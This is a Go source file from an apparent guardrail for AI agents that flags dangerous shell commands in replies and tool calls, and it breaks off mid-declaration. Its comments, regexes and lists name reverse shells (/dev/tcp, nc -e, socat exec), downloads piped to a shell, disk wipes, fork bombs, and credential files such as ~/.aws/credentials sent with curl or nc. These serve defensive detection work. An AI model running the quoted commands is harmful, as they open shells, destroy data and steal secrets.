package app

import (
	"encoding/json"
	"path"
	"regexp"
	"slices"
	"sort"
	"strings"

	"github.com/ayege/cigua/core/domain"
)

// DetectorCodeSafety is the built-in rule for commands that run downloaded
// code or destroy data.
const DetectorCodeSafety = "cigua-code-safety"

// IDAgentCodeExec is CG-AG-006: unexpected code execution by an agent.
const IDAgentCodeExec domain.DetectionID = "CG-AG-006"

// IDMaliciousCode is CG-CODE-001: malicious code or command injection.
const IDMaliciousCode domain.DetectionID = "CG-CODE-001"

const (
	codeSafetyScore = 0.9
	// installerScore: `curl https://named.host/install.sh | sh` in a reply.
	// It is the documented install idiom of many tools (rustup, uv, nvm,
	// Homebrew), so a reply that shows it is reported, not blocked. A tool
	// call that runs it, or a plaintext or bare-IP source, fires.
	installerScore = 0.45
	// toolResultScore caps every score in a tool result. What a tool
	// returned is text the agent reads, not a command it runs: a README, a
	// scanner report or a page that quotes `curl URL | sh` is common, and a
	// block on a tool result has no approval path. Below the default
	// threshold (0.5) the detection is recorded with the inspection and a
	// profile that lowers the threshold flags it; the call that would run
	// the command is judged as a tool call (CG-AG-006, 0.9).
	toolResultScore = 0.45
	maxCodeSpans    = 32
)

// DetectCodeSafety reports shell commands that run code fetched from the
// network or destroy data, which the CRS rules miss at paranoia level 1:
//
//   - piping a download into a shell or interpreter (`curl … | sh`,
//     `bash <(curl …)`, `sh -c "$(wget …)"`, PowerShell `iex (iwr …)`,
//     `powershell -enc <base64>`);
//   - recursive deletion of the file-system root, a home directory or a
//     system directory (`rm -rf /`, `rm -rf ~`, `--no-preserve-root`);
//   - writing to raw disks (`mkfs … /dev/…`, `dd of=/dev/sda`, `> /dev/sda`,
//     `wipefs`, `shred`);
//   - fork bombs;
//   - reverse shells (`/dev/tcp/host/port`, `nc -e`, `mkfifo … nc`,
//     `socat … exec:`, socket code that spawns a shell);
//   - `chmod 777 /` and setuid shells;
//   - a credential file and a network tool in one command
//     (`curl -d @~/.aws/credentials …`, `cat ~/.ssh/id_rsa | nc …`).
//
// Rule for prose versus code: the patterns match command syntax, not words,
// so they fire wherever the syntax appears (prose, inline code, fenced
// block), in replies and in tool calls alike. A security tutorial that quotes
// a working reverse shell is blocked in a reply; set CG-CODE-001 to flag in
// its profile if that is expected. The exceptions are the installer idiom
// above (an https download from a named host piped to a shell) and prose
// that names the pattern with no source (`curl | sh`): reported in a reply,
// fired in a tool call.
//
// A tool call is also read for the command classes of codesafety_toolcall.go
// (environment or credential directory sent over the network, decoded payload
// run by a shell, account and privilege changes, a credential file printed,
// security tools and the firewall switched off, miners), which a reply is not.
//
// A tool call (direction TOOL_CALL) is reported as CG-AG-006, anything else
// as CG-CODE-001 (in a tool result at most toolResultScore). JSON tool-call arguments are decoded first and string
// arrays joined (["rm","-rf","/"]), so JSON escaping hides nothing; their
// detections carry no spans. Every check is linear in the input: substring
// prefilters, then RE2 expressions on the lines that pass them.
//
// An argument of a tool call that holds a Python program is read as one
// (toolprogram.go).
func DetectCodeSafety(text string, dir domain.Direction) []domain.Detection {
	return detectCodeSafety(text, dir, nil)
}

// detectCodeSafety is DetectCodeSafety with the argument names an AgentPolicy
// says hold a program.
func detectCodeSafety(text string, dir domain.Direction, programs []string) []domain.Detection {
	id := IDMaliciousCode
	cs := newCodeScan(dir, len(text))
	if dir == domain.DirectionToolCall {
		id = IDAgentCodeExec
		read := readPrograms(text, programs)
		text = read.body
		for _, h := range read.harms {
			cs.hits = append(cs.hits, codeHit{kind: h, score: codeSafetyScore, span: domain.Span{End: len(text)}})
		}
	}
	if doc, ok := jsonDocument(text); ok {
		cs.noSpans = true
		if cs.toolCall {
			cs.workingDirs(doc, 1)
		}
		cs.walk(doc, 1)
		if cs.toolCall && len(cs.files) > 0 && !cs.budget.over {
			// The strings of a call are in no order the reader knows: they are
			// read again with the files every one of them wrote, so a file one
			// string runs and another downloads is found whichever is first.
			cs.budget, cs.seen = shBudget{left: shellBudget(len(text))}, nil
			cs.walk(doc, 1)
		}
		cs.finish()
		return cs.result(id)
	}
	cs.scan(text, 0)
	cs.finish()
	// JSON escaped in other text is read as it decodes too, with
	// the spans of what was written.
	readings := jsonReadings(text)
	seen := make(map[codeHit]bool, len(cs.hits))
	for _, h := range cs.hits {
		seen[h] = true
	}
	for _, r := range readings {
		rs := newCodeScan(dir, len(r.text))
		rs.scan(r.text, 0)
		rs.finish()
		for _, h := range rs.hits {
			h.span = domain.Span{Start: r.source(h.span.Start), End: r.source(h.span.End)}
			if !seen[h] {
				seen[h] = true
				cs.hits = append(cs.hits, h)
			}
		}
	}
	return cs.result(id)
}

// jsonDocument decodes text when it is a JSON object or array.
func jsonDocument(text string) (any, bool) {
	t := strings.TrimLeft(text, " \t\r\n")
	if t == "" || t[0] != '{' && t[0] != '[' {
		return nil, false
	}
	var doc any
	if json.Unmarshal([]byte(t), &doc) != nil {
		return nil, false
	}
	return doc, true
}

type codeHit struct {
	kind  string
	score float64
	span  domain.Span
}

type codeScan struct {
	toolCall   bool
	toolResult bool // scores are capped at toolResultScore
	refused    bool // no shell takes the string being read (domain.ShellRefuses)
	noSpans    bool
	hits       []codeHit
	// What the shell reader of a tool call keeps across the strings of one
	// call (codesafety_sheval.go): the budget of its work, the directories
	// the call's commands may run in (its working directory arguments), the
	// files they wrote, by cleaned path, with what they hold (fileNames in
	// the order written), and the links they made.
	budget    shBudget
	cwds      []string
	cwdsOver  bool
	files     map[string]stream
	fileNames []string
	links     map[string][]string
	temps     int
	// unsure are the commands the reader could not resolve, reported when
	// the call names a target or a program of the classes (mention).
	unsure  []domain.Span
	mention bool
	seen    map[toolHit]bool
	// fixed is the span every hit takes while the text a nested shell runs
	// is read by the line rules: the command of the call that runs it.
	fixed *domain.Span
	// src maps the offsets of a text with its continuations joined back to
	// the text scanned, which starts at srcOff (scan); nil when it had none.
	src    *jsonReading
	srcOff int
}

// shellBudget is the work the shell reader may spend on a call of n bytes:
// each byte lexed and each word evaluated costs one. A call that needs more
// (a loop inside a loop, a variable that doubles) is reported as not read.
func shellBudget(n int) int { return 1<<16 + 16*n }

func newCodeScan(dir domain.Direction, n int) *codeScan {
	return &codeScan{toolCall: dir == domain.DirectionToolCall, toolResult: dir == domain.DirectionToolResult,
		budget: shBudget{left: shellBudget(n)}}
}

// finish turns what the shell reader could not read into hits: a call that
// used up its budget or its depth, and a command it could not resolve in a
// call that names a target or a program of the classes.
func (cs *codeScan) finish() {
	if !cs.toolCall {
		return
	}
	if cs.budget.over {
		cs.hits = append(cs.hits, codeHit{kind: unreadKind, score: codeSafetyScore})
	}
	if cs.mention {
		for _, sp := range cs.unsure {
			cs.hits = append(cs.hits, codeHit{kind: unsureKind, score: codeSafetyScore, span: sp})
		}
	}
	cs.unsure = nil
}

func (cs *codeScan) add(kind string, score float64, start, end int) {
	if cs.fixed != nil {
		start, end = cs.fixed.Start, cs.fixed.End
	} else if cs.src != nil {
		start, end = cs.srcOff+cs.src.source(start), cs.srcOff+cs.src.source(end)
	}
	if cs.toolCall {
		score = codeSafetyScore
	}
	if cs.toolResult {
		score = min(score, toolResultScore)
	}
	cs.hits = append(cs.hits, codeHit{kind: kind, score: score, span: domain.Span{Start: start, End: end}})
}

func (cs *codeScan) result(id domain.DetectionID) []domain.Detection {
	if len(cs.hits) == 0 {
		return nil
	}
	d := domain.Detection{ID: id, Detector: DetectorCodeSafety}
	kinds := map[string]bool{}
	for _, h := range cs.hits {
		d.Score = max(d.Score, h.score)
		kinds[h.kind] = true
		if !cs.noSpans && len(d.Spans) < maxCodeSpans {
			d.Spans = append(d.Spans, h.span)
		}
	}
	names := make([]string, 0, len(kinds))
	for k := range kinds {
		names = append(names, k)
	}
	sort.Strings(names)
	d.Message = "dangerous command: " + strings.Join(names, ", ")
	return []domain.Detection{d}
}

// walk scans every string of a decoded JSON document, the members of an
// object in the order of their names; an array of strings is also scanned
// joined with spaces and, in a tool call, run as an argv list. A string
// that is itself a JSON document (the arguments string of a tool call) is
// walked instead, up to maxJSONDepth decodings, as the document itself is;
// depth is the decodings so far. A tool call that writes a file (a path and
// a content argument) is read as a write to the file its path names.
func (cs *codeScan) walk(v any, depth int) {
	switch t := v.(type) {
	case string:
		if depth < maxJSONDepth {
			if doc, ok := jsonDocument(t); ok {
				cs.refused = false
				cs.walk(doc, depth+1)
				return
			}
		}
		cs.scan(t, 0)
	case map[string]any:
		keys := make([]string, 0, len(t))
		writes := false
		for k := range t {
			keys = append(keys, k)
			writes = writes || writeContentKeys[normKey(k)]
		}
		slices.Sort(keys)
		for _, k := range keys {
			if p, ok := t[k].(string); ok && cs.toolCall && writes && writePathKeys[normKey(k)] {
				r := newShEval(cs)
				r.writeFile(field{s: ownMarks(p)}, stream{taint: tOutside})
			}
			// A line a shell refuses runs nothing where the tool puts it in,
			// unless the tool runs the argument itself, in a shell of its choice.
			s, ok := t[k].(string)
			cs.refused = ok && cs.toolCall && !domain.CommandArgument(normKey(k)) && domain.ShellRefuses(s)
			cs.walk(t[k], depth)
			cs.refused = false
		}
	case []any:
		parts := make([]string, 0, len(t))
		for _, e := range t {
			if s, ok := e.(string); ok {
				parts = append(parts, s)
				if depth < maxJSONDepth {
					if doc, ok := jsonDocument(s); ok {
						cs.walk(doc, depth+1)
					}
				}
			} else {
				cs.walk(e, depth)
			}
		}
		if len(parts) == 0 {
			return
		}
		cs.scan(strings.Join(parts, " "), 0)
		if !cs.toolCall || len(parts) < 2 {
			return
		}
		if strings.ContainsAny(strings.TrimSpace(parts[0]), " \t\n") {
			// A list of command lines, not the words of one.
			for _, p := range parts {
				cs.shell(p, 0)
			}
			return
		}
		r := newShEval(cs)
		r.depth = 1
		fs := make([]field, len(parts))
		for i, p := range parts {
			fs[i] = field{s: ownMarks(p)}
		}
		if r.spend(len(fs)) {
			r.run(newArgv(fs, stream{}), 0, true)
		}
	}
}

// ownMarks returns text of a call as a word of the shell reader: a byte the
// reader uses as a mark is text it does not follow.
func ownMarks(s string) string {
	if !strings.ContainsAny(s, outsideAny+numAny) {
		return s
	}
	return strings.Map(func(c rune) rune {
		if c == rune(outsideAny[0]) || c == rune(numAny[0]) {
			return rune(hiddenAny[0])
		}
		return c
	}, s)
}

// workingDirs collects the working directory arguments of a tool call, in
// the whole document: each is a directory its relative paths may be in
// (cwd: ~/.ssh, cmd: echo k >> authorized_keys). With more than the reader
// follows, or one too deep, the call's relative paths are read in every
// directory a name is sensitive in (hiddenCwds).
func (cs *codeScan) workingDirs(v any, depth int) {
	switch t := v.(type) {
	case string:
		if depth < maxJSONDepth {
			if doc, ok := jsonDocument(t); ok {
				cs.workingDirs(doc, depth+1)
			}
		}
	case map[string]any:
		keys := make([]string, 0, len(t))
		for k := range t {
			keys = append(keys, k)
		}
		slices.Sort(keys)
		for _, k := range keys {
			d, ok := t[k].(string)
			if !ok || !cwdKeys[normKey(k)] || d == "" {
				cs.workingDirs(t[k], depth)
				continue
			}
			d = lowerASCII(ownMarks(d))
			for _, h := range []string{"$home", "${home}"} {
				if d == h || strings.HasPrefix(d, h+"/") {
					d = "~" + d[len(h):]
				}
			}
			d = path.Clean(d)
			if cs.cwdsOver || len(cs.cwds)+len(hiddenCwds) >= maxCwds || len(d) > maxCwdLen {
				if !cs.cwdsOver {
					cs.cwdsOver = true
					cs.cwds = append(cs.cwds, hiddenCwds...)
				}
				continue
			}
			if !slices.Contains(cs.cwds, d) {
				cs.cwds = append(cs.cwds, d)
			}
		}
	case []any:
		for _, e := range t {
			cs.workingDirs(e, depth)
		}
	}
}

// writePathKeys name the file a write tool writes; writeContentKeys the text it
// writes there (Write and Edit, MCP write_file and edit_file), lower case and
// without "_".
var (
	writePathKeys    = map[string]bool{pathName: true, "filepath": true, "file": true, "filename": true, "target": true, "dest": true, keyDestination: true}
	writeContentKeys = map[string]bool{"content": true, "contents": true, "text": true, "newstring": true, "newstr": true, "newtext": true, "filetext": true, "edits": true}
)

func normKey(k string) string { return strings.ReplaceAll(strings.ToLower(k), "_", "") }

// shell reads text as the shell command of a tool call (codesafety_sheval.go).
func (cs *codeScan) shell(text string, off int) {
	if len(cs.hits) >= maxToolCallHits || cs.budget.over {
		return
	}
	cs.mention = cs.mention || mentionsSensitive(text)
	r := newShEval(cs)
	r.off = off
	r.script(text, 0, nil, stream{})
}

// scan checks text line by line, with its continuations joined (a backslash
// before a newline); off is added to every span, which point at the bytes of
// text. The shell reader leaves out a string no shell takes.
func (cs *codeScan) scan(text string, off int) {
	if cs.toolCall && !cs.refused {
		cs.shell(text, off)
	}
	if r := continuations(text); r != nil {
		prev, prevOff := cs.src, cs.srcOff
		cs.src, cs.srcOff = r, off
		cs.lines(r.text, 0)
		cs.src, cs.srcOff = prev, prevOff
		return
	}
	cs.lines(text, off)
}

func (cs *codeScan) lines(text string, off int) {
	for len(text) > 0 {
		line := text
		if i := strings.IndexByte(text, '\n'); i >= 0 {
			line, text = text[:i], text[i+1:]
		} else {
			text = ""
		}
		cs.line(line, off)
		off += len(line) + 1
	}
}

// lowerASCII lower-cases ASCII letters and turns backslashes into slashes,
// keeping every byte offset.
func lowerASCII(s string) string {
	b := []byte(s)
	for i, c := range b {
		switch {
		case c >= 'A' && c <= 'Z':
			b[i] = c + 32
		case c == '\\':
			b[i] = '/'
		}
	}
	return string(b)
}

var (
	reURL       = regexp.MustCompile(`(?:https?|ftp)://[^\s'"|)<>` + "`" + `]+`)
	rePSExec    = regexp.MustCompile(`\b(?:iex|invoke-expression)\b`)
	rePSFetch   = regexp.MustCompile(`\b(?:iwr|irm|invoke-webrequest|invoke-restmethod|downloadstring|downloadfile|net\.webclient|start-bitstransfer)\b`)
	rePSEncoded = regexp.MustCompile(`\b(?:powershell|pwsh)(?:\.exe)?\b[^\n]*\s-e(?:nc|ncodedcommand)?\s+[a-z0-9+/=]{16,}`)
	reMkfs      = regexp.MustCompile(`\bmkfs(?:\.[a-z0-9]+)?\b[^\n]*/dev/`)
	reDD        = regexp.MustCompile(`\bdd\b[^\n]*\bof=/dev/(?:sd|hd|nvme|xvd|vd|disk|rdisk|mmcblk)`)
	reDiskWrite = regexp.MustCompile(`>\s*/dev/(?:sd|hd|nvme|xvd|vd|disk|rdisk|mmcblk)[a-z0-9]*`)
	reWipe      = regexp.MustCompile(`\b(?:wipefs|shred)\b[^\n]*/dev/`)
	reForkBomb  = regexp.MustCompile(`([a-z_:.][a-z0-9_:.]*)\s*\(\)\s*\{\s*([a-z_:.][a-z0-9_:.]*)\s*\|\s*([a-z_:.][a-z0-9_:.]*)\s*&`)
	reDevTCP    = regexp.MustCompile(`/dev/(?:tcp|udp)/[^/\s]+/[0-9]+`)
	reNCExec    = regexp.MustCompile(`\b(?:nc|ncat|netcat)(?:\.[a-z]+)?\b[^\n;&]*(?:\s-[a-z]*e\s|\s-c\s|\s--(?:sh-)?exec\b)`)
	reNetTool   = regexp.MustCompile(`\b(?:nc|ncat|netcat|telnet|curl|wget|scp|rsync|s?ftp|socat|rclone|gsutil|aws\s+s3|iwr|irm|invoke-webrequest|invoke-restmethod)\b|/dev/tcp/`)
	reSocat     = regexp.MustCompile(`\bsocat\b[^\n]*\b(?:exec|system):`)
	reChmod     = regexp.MustCompile(`\bchmod\s+(?:-[a-z]+\s+)*(?:0?777|a\+rwx|ugo\+rwx)\s+["']?(?:/|~|\$home|\$\{home\})["']?(?:\s|$|\*|;|&|\|)|\bchmod\s+(?:-[a-z]+\s+)*(?:[ugoa]*\+s|[0-7]?[4-7][0-7]{3})\s+\S*/(?:ba|z|da)?sh\b`)
)

// credentialPaths are files whose contents are credentials.
var credentialPaths = []string{".aws/credentials", sshKeyPrefix, ".netrc", ".git-credentials", "/etc/shadow", "/etc/gshadow", ".kube/config",
	".docker/config.json", ".npmrc", ".pypirc", "application_default_credentials", ".config/gh/hosts.yml",
	".config/gcloud/access_tokens.db", ".config/gcloud/credentials.db", ".config/gcloud/legacy_credentials", ".azure/msal_token_cache",
	".azure/accesstokens.json", ".azure/service_principal_entries", ".gnupg/private-keys-v1.d", ".gnupg/secring.gpg", ".vault-token", ".pgpass",
	".terraform.d/credentials.tfrc.json"}

func (cs *codeScan) line(raw string, off int) {
	l := lowerASCII(raw)
	at := func(kind string, score float64, loc []int) {
		if loc != nil {
			cs.add(kind, score, off+loc[0], off+loc[1])
		}
	}
	// plain is the line without the quotes and escapes a word can hide a
	// command name behind (c\url, "cu"rl), for the prefilters; a $'...' word
	// can hide any name (hidden), so its line passes them all.
	plain, hidden := l, strings.Contains(raw, "$'")
	if strings.ContainsAny(raw, `\'"`) {
		plain = lowerASCII(quoteStripper.Replace(raw))
	}
	has := func(name string) bool { return hidden || strings.Contains(plain, name) }
	if has("curl") || has("wget") || has("fetch") {
		for _, loc := range fetchToShell(raw, l) {
			cs.add("download piped to a shell", pipeScore(raw, loc), off+loc[0], off+loc[1])
		}
	}
	if strings.Contains(l, "iex") || strings.Contains(l, "invoke-expression") {
		if loc := rePSExec.FindStringIndex(l); loc != nil && rePSFetch.MatchString(l) {
			at("PowerShell download executed", codeSafetyScore, loc)
		}
	}
	if strings.Contains(l, " -e") && (strings.Contains(l, "powershell") || strings.Contains(l, "pwsh")) {
		at("encoded PowerShell command", codeSafetyScore, rePSEncoded.FindStringIndex(l))
	}
	if has("rm") {
		cs.rm(raw, l, off)
	}
	if strings.Contains(l, "/dev/") {
		// Each expression runs only when its own literal is present.
		for _, c := range []struct {
			lit string
			re  *regexp.Regexp
		}{{"mkfs", reMkfs}, {"of=/dev/", reDD}, {">", reDiskWrite}, {"wipefs", reWipe}, {"shred", reWipe}} {
			if strings.Contains(l, c.lit) {
				if loc := c.re.FindStringIndex(l); loc != nil {
					at("raw disk overwritten", codeSafetyScore, loc)
					break
				}
			}
		}
	}
	if strings.Contains(l, "()") && strings.Contains(l, "&") {
		for _, m := range reForkBomb.FindAllStringSubmatchIndex(l, maxCodeSpans) {
			a, b, c := l[m[2]:m[3]], l[m[4]:m[5]], l[m[6]:m[7]]
			if a == b && b == c {
				at("fork bomb", codeSafetyScore, m[:2])
			}
		}
	}
	if strings.Contains(l, "%0|%0") {
		at("fork bomb", codeSafetyScore, []int{strings.Index(l, "%0|%0"), strings.Index(l, "%0|%0") + 5})
	}
	cs.reverseShell(l, off)
	if strings.Contains(l, "chmod") {
		at("world-writable root or setuid shell", codeSafetyScore, reChmod.FindStringIndex(l))
	}
	cs.credentialExfil(l, off)
}

// scriptRunners are the interpreters, besides the POSIX shells
// (posixShells), that a download is piped into.
var scriptRunners = map[string]bool{cmdPerl: true, "ruby": true, cmdNode: true, "php": true, "iex": true, "source": true, "eval": true, ".": true}

func isShellWord(w string) bool {
	w = strings.TrimPrefix(strings.TrimPrefix(w, "/usr"), "/bin/")
	if posixShells[w] || scriptRunners[w] {
		return true
	}
	if rest, ok := strings.CutPrefix(w, "python"); ok {
		return strings.Trim(rest, "0123456789.") == ""
	}
	return false
}

// proseQuotes are the quotes and brackets prose puts around a command,
// typographic quotes included (“curl … | sh”, ‘… | bash’, [curl … | sh]).
const proseQuotes = `"'“”‘’«»[]`

// proseTrim strips what prose puts around a word: the quotes of a quoted
// command and the punctuation that ends a clause, so `"… | bash"`, `… | sh.`
// and `… | sh,` name the shell. A redirection written against the
// word ends it (`… | sh>/dev/null`). A word that is only punctuation (the
// dot command) is kept as it is.
func proseTrim(w string) string {
	if i := strings.IndexAny(w, "<>"); i > 0 {
		w = w[:i]
	}
	t := strings.TrimLeft(w, proseQuotes)
	if r := strings.TrimRight(t, proseQuotes+`.,;:!?…`); r != "" {
		return r
	}
	return strings.TrimRight(t, proseQuotes)
}

func isFetchWord(w string) bool { return w == cmdCurl || w == cmdWget || w == "fetch" }

// pipeFilters pass a download on unchanged or decoded, so a shell after them
// still runs it (`curl … | base64 -d | sh`, `curl … | tee log | sh`).
var pipeFilters = map[string]bool{"tee": true, "cat": true, cmdBase64: true, "gunzip": true, "zcat": true,
	"xxd": true, cmdOpenssl: true, "tr": true, "rev": true, "sed": true, cmdGrep: true, "head": true, "tail": true}

// isPipeShell is isShellWord for the word after a pipe, which may also name
// the user's shell through $SHELL.
func isPipeShell(w string) bool {
	return w == "$shell" || w == "${shell}" || isShellWord(w)
}

// quoteStripper drops the quotes and escapes of a line for the prefilters.
var quoteStripper = strings.NewReplacer(`\`, "", `'`, "", `"`, "")

// fetchToShell finds a download piped into a shell (`curl … | sh`) or
// substituted into one (`bash <(curl …)`, `sh -c "$(wget …)"`). It walks the
// line once by tokens, so it is linear in the line. raw is the line, l the
// line lower-cased (lowerASCII).
func fetchToShell(raw, l string) [][]int {
	return payloadToShell(raw, l, func(words []string, i int) bool { return isFetchWord(words[i]) })
}

// Command names the tool-call rules and the pipeline reader share.
const (
	cmdCurl       = "curl"
	cmdBase64     = "base64"
	cmdOpenssl    = "openssl"
	cmdSudo       = "sudo"
	cmdWget       = "wget"
	cmdSocat      = "socat"
	cmdTimeout    = "timeout"
	cmdBash       = "bash"
	cmdPerl       = "perl"
	cmdPwsh       = "pwsh"
	cmdPowershell = "powershell"
	cmdNode       = "node"
	cmdKubectl    = "kubectl"
	cmdXargs      = "xargs"
	cmdSkill      = "skill"
	cmdEcho       = "echo"
	cmdPrintf     = "printf"
	cmdGpasswd    = "gpasswd"
	// sshKeyPrefix starts the name of a private key in ~/.ssh.
	sshKeyPrefix = ".ssh/id_"
)

// payloadToShell finds a payload (isSource reports the word that starts it,
// words[i] its command name) piped or substituted into a shell. Each word is
// read as the shell reads it (unquote: c\url, "curl", s\h).
func payloadToShell(raw, l string, isSource func(words []string, i int) bool) [][]int {
	toks := wordSpans(l, shellBreaks)
	words := make([]string, len(toks))
	names := make([]string, len(toks)) // the command name of each word, without a path
	for k, t := range toks {
		words[k] = unquote(raw[t[0]:t[1]])
		w := strings.Trim(words[k], "/")
		names[k] = w[strings.LastIndexByte(w, '/')+1:]
	}
	word := func(k int) string { return words[k] }
	// The flags of sudo, env and xargs are read in the case written: sudo
	// -H takes no value, -h does.
	cased := func(k int) string { return strings.Trim(unquoteText(raw[toks[k][0]:toks[k][1]]), proseQuotes) }
	var out [][]int
	fetchAt := -1 // byte offset of the payload's command in the current pipeline stage
	opened := -1  // the first word of the open $(...) or <(...), whose pipeline a shell runs
	prevEnd := 0
	for i := 0; i < len(toks) && len(out) < maxCodeSpans; i++ {
		if gap := l[prevEnd:toks[i][0]]; strings.IndexByte(gap, ')') >= 0 {
			opened = -1
		} else if strings.HasSuffix(strings.TrimRight(gap, " \t"), "(") {
			opened = i
		}
		prevEnd = toks[i][1]
		w := strings.Trim(words[i], `/`)
		switch {
		case w == ";" || w == "&" && !redirectAmp(l, toks[i]):
			fetchAt, opened = -1, -1
		case w == "|":
			if fetchAt < 0 {
				continue
			}
			// The next stage, after sudo [flags], env VAR=value and the
			// prefixes that run the command they are given, and the
			// command xargs runs with the payload as its words.
			j := runCommand(word, cased, i+1, len(toks))
			if j < len(toks) && CommandName(words[j]) == cmdXargs {
				j = xargsCommand(cased, j+1, len(toks))
			}
			if j < len(toks) {
				switch next := proseTrim(words[j]); {
				case isPipeShell(next) || isPipeShell(CommandName(next)):
					out = append(out, []int{fetchAt, toks[j][1]})
				case pipeFilters[CommandName(next)]:
					continue // the payload goes on to the next stage
				}
			}
			fetchAt = -1
		case isSource(names, i):
			if fetchAt < 0 {
				fetchAt = toks[i][0]
			}
			// Substitution: the previous tokens are `<shell> [-c] ["]$(` or
			// `<shell> <(`, before the payload or before the pipeline it is
			// in (eval "$(echo … | base64 -d)").
			subst := substitutedInto(l, toks, i)
			if subst < 0 && opened >= 0 && opened < i {
				subst = substitutedInto(l, toks, opened)
			}
			if subst >= 0 {
				out = append(out, []int{subst, toks[i][1]})
			}
		}
	}
	return out
}

// runCommand returns the index of the command word that the stage of words
// j to end-1 runs (word(k) is word k as the shell reads it): past sudo and
// doas with their flags and the values of those, env, nice and timeout with
// theirs, the other prefixes that run the command they are given, the
// reserved words a shell reads before a command (if, then, do, !, {), flags
// and VAR=value words, and redirections. A prefix written with its path
// (/usr/bin/sudo) is the prefix. It returns end when the stage runs none.
// cased(k) is word k in the case written, in which the flags are read (sudo
// -H takes no value, -h does).
func runCommand(word, cased func(int) string, j, end int) int {
	prev := ""
	for j < end {
		raw := word(j)
		n := CommandName(raw)
		flag := cased(j)
		switch {
		case raw == "&": // of a redirection (&>file): an operator would have ended the stage
		case (prev == cmdSudo || prev == cmdDoas) && (sudoValueFlags[flag] || sudoCluster(flag)),
			prev == "env" && (flag == "-u" || flag == "-C" || flag == "--unset" || flag == flagChdir), prev == cmdNice && flag == "-n",
			prev == cmdTimeout && (flag == "-s" || flag == "-k" || flag == flagSignal || flag == "--kill-after"),
			prev == "stdbuf" && (flag == "-i" || flag == "-o" || flag == "-e"):
			j += 2
			continue
		case redirWords(word, j, end) > 0:
			// A redirection before the command (< file cat, 2>/dev/null cmd).
			j += redirWords(word, j, end)
			continue
		case prev == cmdTimeout && !strings.HasPrefix(raw, "-"):
			prev = "" // its duration
		case n == cmdSudo || n == cmdDoas || n == "env" || n == cmdNice || n == cmdTimeout || n == "stdbuf":
			prev = n
		case n == cmdExec || n == cmdCommand || n == "nohup" || n == prefixTime || n == "setsid" || n == "builtin" || n == wordCoproc || shellPrefixes[raw],
			// busybox and toybox run the applet they are given; unbuffer
			// and fakeroot the command.
			n == "busybox" || n == "toybox" || n == "unbuffer" || n == "fakeroot":
		case strings.HasPrefix(raw, "-") || strings.Contains(raw, "="):
		default:
			return j
		}
		j++
	}
	return end
}

// sudoCluster reports a cluster of sudo flags that ends in one whose value
// is the next word (-Hu root); in -uroot the rest of the word is the value.
func sudoCluster(flag string) bool {
	if len(flag) < 3 || flag[0] != '-' || flag[1] == '-' {
		return false
	}
	for i := 1; i < len(flag)-1; i++ {
		if sudoValueFlags["-"+flag[i:i+1]] {
			return false
		}
	}
	return sudoValueFlags["-"+flag[len(flag)-1:]]
}

// substitutedInto returns the start of the shell command that runs the
// output of the fetch at token i through $(…) or <(…), or -1.
func substitutedInto(l string, toks [][2]int, i int) int {
	start := toks[i][0]
	k := start - 1
	for k >= 0 && (l[k] == ' ' || l[k] == '\t') {
		k--
	}
	if k < 1 || l[k] != '(' || (l[k-1] != '$' && l[k-1] != '<') {
		return -1
	}
	// The token holding "$(" or "<(" ends the shell's argument list; walk
	// back over an optional quote and -c to the shell word.
	for j := i - 1; j >= 0 && j >= i-4; j-- {
		w := strings.Trim(l[toks[j][0]:toks[j][1]], `"'/$<(`)
		if w == "" || w == "-c" {
			continue
		}
		if isShellWord(w) {
			return toks[j][0]
		}
		return -1
	}
	return -1
}

// pipeScore scores a download piped to a shell in a reply: an https URL to
// a named host is the installer idiom (reported); plaintext, a bare IP or no
// visible URL fires. A download with no source at all, only flags or a
// placeholder (`curl | sh`, `curl … | sh`, `wget -O- URL | bash`), is prose
// naming the pattern and downloads nothing, so it is reported too; a source
// the reply hides (`curl "$u" | sh`, `curl evil.example/x | sh`) still fires.
func pipeScore(raw string, loc []int) float64 {
	span := raw[loc[0]:loc[1]]
	u := reURL.FindString(span)
	if u == "" {
		if namesThePattern(lowerASCII(span)) {
			return installerScore
		}
		return codeSafetyScore
	}
	if _, insecure, _ := sourceTrust(u); insecure || !strings.HasPrefix(strings.ToLower(u), "https://") {
		return codeSafetyScore
	}
	return installerScore
}

// pipePlaceholders stand for a URL in prose.
var pipePlaceholders = map[string]bool{"…": true, "...": true, "url": true, "<url>": true}

// namesThePattern reports a pipeline span (lower-cased) whose download stage
// has no source: after the fetch word, up to the first pipe, only flags and
// placeholders.
func namesThePattern(span string) bool {
	toks := wordSpans(span, shellBreaks)
	for _, t := range toks[min(1, len(toks)):] {
		w := span[t[0]:t[1]]
		if w == "|" {
			return true
		}
		if strings.HasPrefix(w, "-") {
			continue
		}
		if p := strings.Trim(w, proseQuotes+"/"); p != "" && !pipePlaceholders[p] {
			return false
		}
	}
	return false
}

func (cs *codeScan) reverseShell(l string, off int) {
	if strings.Contains(l, "/dev/tcp/") || strings.Contains(l, "/dev/udp/") {
		if loc := reDevTCP.FindStringIndex(l); loc != nil {
			cs.add("reverse shell", codeSafetyScore, off+loc[0], off+loc[1])
		}
	}
	if strings.Contains(l, "nc") || strings.Contains(l, "netcat") {
		if loc := reNCExec.FindStringIndex(l); loc != nil {
			cs.add("reverse shell", codeSafetyScore, off+loc[0], off+loc[1])
		}
		if i := strings.Index(l, "mkfifo"); i >= 0 && reNetTool.MatchString(l) {
			cs.add("reverse shell", codeSafetyScore, off+i, off+len(l))
		}
	}
	if strings.Contains(l, "socat") {
		if loc := reSocat.FindStringIndex(l); loc != nil {
			cs.add("reverse shell", codeSafetyScore, off+loc[0], off+loc[1])
		}
	}
	sock := strings.Index(l, "socket")
	if sock < 0 {
		sock = strings.Index(l, "fsockopen")
	}
	if sock >= 0 {
		for _, sh := range []string{"dup2", "pty.spawn", "/bin/sh", "/bin/bash", "cmd.exe", cmdPowershell} {
			if strings.Contains(l, sh) {
				cs.add("reverse shell", codeSafetyScore, off+sock, off+len(l))
				return
			}
		}
	}
}

func (cs *codeScan) credentialExfil(l string, off int) {
	for _, p := range credentialPaths {
		i := strings.Index(l, p)
		if i < 0 {
			continue
		}
		if p == sshKeyPrefix {
			// Public keys are meant to be shared.
			end := i + len(p)
			for end < len(l) && l[end] != ' ' && l[end] != '\t' && l[end] != '"' && l[end] != '\'' {
				end++
			}
			if strings.HasSuffix(l[i:end], ".pub") {
				continue
			}
		}
		if loc := reNetTool.FindStringIndex(l); loc != nil {
			cs.add("credential file sent over the network", codeSafetyScore, off+min(i, loc[0]), off+len(l))
			return
		}
	}
}

// Recursive deletion targets that destroy a system or a user's data.
var rmTargets = map[string]bool{"/": true, "/*": true, "~": true, "$home": true, "${home}": true, "/home": true, "/root": true,
